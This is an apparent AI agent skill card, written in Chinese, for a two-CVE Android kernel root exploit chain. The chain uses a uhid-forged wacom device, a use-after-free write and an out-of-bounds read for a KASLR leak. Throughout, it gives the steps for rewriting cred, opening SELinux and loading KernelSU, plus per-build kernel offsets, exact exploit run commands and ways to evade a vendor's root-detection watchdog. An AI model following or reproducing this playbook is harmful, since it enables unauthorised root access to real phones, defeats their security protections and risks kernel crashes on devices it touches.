---
name: android-wacom-uhid-lpe
aliases: ["安卓shell提到root", "uhid伪造设备提权", "手机从shell提root", "内核uaf改cred提权"]
description: >-
  Use when 安卓 5.15/6.18 内核要从 shell 提 root：uhid 伪造 wacom sibling → UAF 固定 8 字节写 →
  改 cred → KernelSU 落地（双 CVE 链）。
metadata:
  hermes:
    tags: android, lpe, 提权, 内核提权, kernel, uaf, use-after-free, uhid, wacom, hid, kallsyms, kaslr, kernelsu, ksu, arm64, aarch64, tracefs, avc, selinux, cve-2026-99491, cve-2026-98499, 5.15, 6.18, redmi-k70, oneplus-16, vermeer, pyb110, shell-to-root, 临时root
---

# 安卓 wacom HID sibling UAF 提权（99491 + 98499 链）

## 什么时候用

- 已拿安卓 `shell` 域（adb shell / 应用 RCE 落到 shell / 有 `/data/local/tmp` 可执行）
- 内核 5.15.x-android / 6.18.x-android，机型带 wacom 触控（平板、部分旗舰：Redmi K70 `vermeer` 5.15.178、OnePlus 16 `PYB110` 6.18.21 已验证）
- `/dev/uhid` 对 shell 可访问
- 目标：临时 root（KernelSU 用户态）用于取证/取数，不是永久改分区

## 一句话根因

`wacom_wac_shared->touch_input` 缓存了 stylus+touch 配对的 sibling `input_dev`。移除 sibling 时把它 free 了但**没清指针**，活着的 pad 继续 `input_report_switch` 往已释放内存写（`wacom_wac_pad_event`）。`/dev/uhid` 让 shell 域自己建设备对并供全部 report —— free 和 re-report 两端都由用户态控制。

`99491` 给的是写原语；`98499`（同一 wacom surface，同样未修）给的是 OOB 读，用来泄 KASLR。**这是双 CVE 链，不是单洞。**

## 四步链（两版通用）

1. **KASLR leak（98499）**：uhid 描述符里伪造 ToolSerial usage 数组 → `wacom_wac_pen_serial_enforce()` 在 `uhid_device + off + 4*index` 读 32 位，经 `EV_MSC/MSC_SERIAL` 送到 shell 可读的 evdev → 拿 `uhid_device_add_worker` 的 CFI thunk → 减链接地址得 slide
2. **cred 发现**：shell 在 `readtracefs` 且 `kmem/rss_stat/trigger` 世界可写 → 子进程 exec 后，committed cred 与 SELinux blob 成对出现在 per-CPU 原始 trace（cred `bytes_req=0xb0`(5.15)/`0xb8`(6.18)，`prepare_creds` 分配点低 21 位可查）
3. **写原语（99491）**：UAF 释放 sibling `input_dev`（kmalloc-2k）→ skb spray 回收成假 `input_dev`，`vals` 指针任意 → pad 的 MUTE report 仍调 `input_event()` → `input_handle_event()` 往该指针写**固定 8 字节、无间接调用**（classic CFI 不参与）。两个词：
   - 开关词 `05 00 0e 00 00 00 00 00`（`{EV_SW, SW_MUTE_DEVICE, 0}`）
   - SYN 词：`sw[]` 状态位留空 → 开关事件被丢弃，`input_sync()` 的 `EV_SYN/SYN_REPORT` 追加 `input_value(0,0,0)` = 8 个干净零字节
4. **凭据 + 落地**：改 `cred` 的 euid/fsuid/caps；开 SELinux 窗口；`finit_module` 加载打过 slide 的 `kernelsu.ko`；恢复 Enforcing；`ksud install` + `GRANT_ROOT` → `su -c id` 得 `uid=0` / `u:r:ksu:s0`

## 版本偏移表（唯一硬判据，换 build 必须重算）

| 项 | 5.15.178（Redmi K70） | 6.18.21（OnePlus 16） |
|---|---|---|
| ToolSerial OOB 基址 | `uhid + 0x58 + 4*index` | `uhid + 0x50 + 4*index` |
| leak 命中 index | 2288 / 2289 | 2286 / 2287 |
| `work.func` | — | `+0x2408` |
| `input_dev` 关键偏移 | — | `evbit@0x28 swbit@0xc8 sw@0x1c0 num_vals@0x5e8 max_vals@0x5ec vals@0x5f0`，`sizeof=0x640` |
| cred patch | `cred+0x10`(euid/sgid) + `R+0x36/+0x3a/+0x3e`(CapEff/CapBnd) | SYN@`cred+0x20`(fsuid/fsgid) + switch@`cred+0x42`(CapEff) |
| SELinux 窗口 | **不写 `selinux_state`**：改 AVC 决策节点 `node+28` 置 `AVD_FLAGS_PERMISSIVE`(bit0)，走合法 `setenforce` | 直接写 `selinux_state+0` 清 enforcing（`initialized@1` 用 switch 词恢复），reload 运行策略，卸 `oplus_secure_guard_new` |
| trace 记录布局 | — | `call_site@+8 ptr@+16 string@+24 bytes_req@+32 bytes_alloc@+40` |

AVC 节点布局（5.15）：`ssid@0 tsid@4 tclass@8 avd.allowed@12 auditallow@16 auditdeny@20 seqno@24 flags@28 xp_node@32 hash@40 rhead@56`（72 B）。

## 复现命令

```bash
# 5.15 完整 EXP（无子命令，直接跑全链）
cd /root/TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/woshigenm__CVE-2026-99491
make exp && adb push build/exp /data/local/tmp/exp
adb shell chmod 755 /data/local/tmp/exp
adb shell /data/local/tmp/exp --spray 4096 --spread 300 --cpu 0 \
  --syms /data/local/tmp/ko-syms-5.15.178.txt
adb shell su -c id && adb shell getenforce      # 期望 uid=0 / u:r:ksu:s0 / Enforcing

# 6.18 快链（一条命令跑完发现→改 cred→开窗→reload→卸 guard→加载 KO→修 audio 规则）
cd /root/TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/Yunnijian__CVE-2026-99491
adb shell '/data/local/tmp/ctest -e /data/local/tmp/agent -f'
# 期望 [f] fast rc=0 + kernelsu ... Live，之后 Enforcing
```

前置资产（设备侧）：`/data/local/tmp/ksu.ko`（KernelSU 管理器 APK 里 `libksud.so debug extract-binary <KMI>_kernelsu.ko` 提）、符号表/`pkg.list`（6.18 需把 KO 内 `packages.list` 路径重定向到 `/data/local/tmp/pkg.list` 并写 `<manager-pkg> <manager-uid>`）。

## 打之前先预检

- `src/vuln_precheck.h`（5.15）/ `tools/ctest.c` 的 probe 段：确认 `/dev/uhid` 可开、wacom pad 存在、内核版本落在已验证区间
- `cat /proc/version`、`getenforce`、`ls -l /dev/uhid`、`cat /proc/kallsyms | head`（有符号就省掉 leak 步）
- tracefs：`ls /sys/kernel/tracing/` 里 `kmem` 事件与 `rss_stat/trigger` 的权限位

## 坑（每条都是实测踩出来的）

- **race**：reclaim 未命中会偶发 kernel panic（pad 报告命中垃圾对象），这是写原语的固有风险，不是脚本 bug
- 每次直接写都是独立 UAF，miss 了就补射：caps 阶段按回读 `CapEff/CapBnd` 逐写 8 轮；AVC 阶段 SYN 写 + 节点重抓各 4 轮
- `adb push` 不保证落盘：panic 重启后二进制可能变同尺寸全零文件（exec 静默失败）→ 每次 `md5sum` 比对宿主
- ColorOS/oplus 有 `oplus_secure_guard_new` 看门狗：工作进程 uid/euid 变 0 且无 setuid 调用 → `root_check` kevent → exsystemservice 弹重启。6.18 只做 minimal patch（uid/euid 留 2000，只提 fsuid/caps）
- 6.18：KSU 运行时注入策略会丢部分 vendor allow（实测 `hal_audio_default`）→ audio HAL 起不来、框架重启卡动画，要 `ksud sepolicy patch 'permissive hal_audio_default'`
- 6.18：**KO live 之后别再 reload 原厂策略**，注入的 `ksu` 域会被冲掉，su 掉回 `shell` 域
- 5.15：不要写 `selinux_state-6` 清 enforcing —— 8 字节词会砸烂 `sel_netport_hash[255].list.prev`，port-255 bind / `sel_netport_flush` 直接 panic（文档里 #344–#346 实证）
- 6.18 的 `ksu_cred` 继承 loader 凭据（uid/euid 2000 非 root），依赖真 root 模板的 sucompat/mount helper 没验证
- 符号表和 KO 绑死 build + KMI，换机型必须重生成（`tools/ksu_syms.h` 是 6.18.21 `g7fcbff` 专用）
- 5.15 里 `enforce` 是 `0644 root:root`，shell 走 owner DAC 位打开（capability class 检查会拒 `CAP_DAC_OVERRIDE`）；0771 的 `/data/local/tmp` 下 fsuid 0 建不了文件，proof 文件要父进程预建成 0666
- CMakeLists 不是唯一入口：5.15 用 GNU make + NDK r29（`NDK=` 可覆盖），产物在 `build/`

## 相关卡

`arm-aarch64-exploit-lab`（ARM64 利用基线/ROP/qemu）、`android-kernel-hook-and-detection-bypass`（KSU/内核 hook 检测面对抗）、`lpe-miss-pack-2026`、`android-unpacking-decision-tree`、`mobile-app-pentest`、`exploit-target-router-2026`
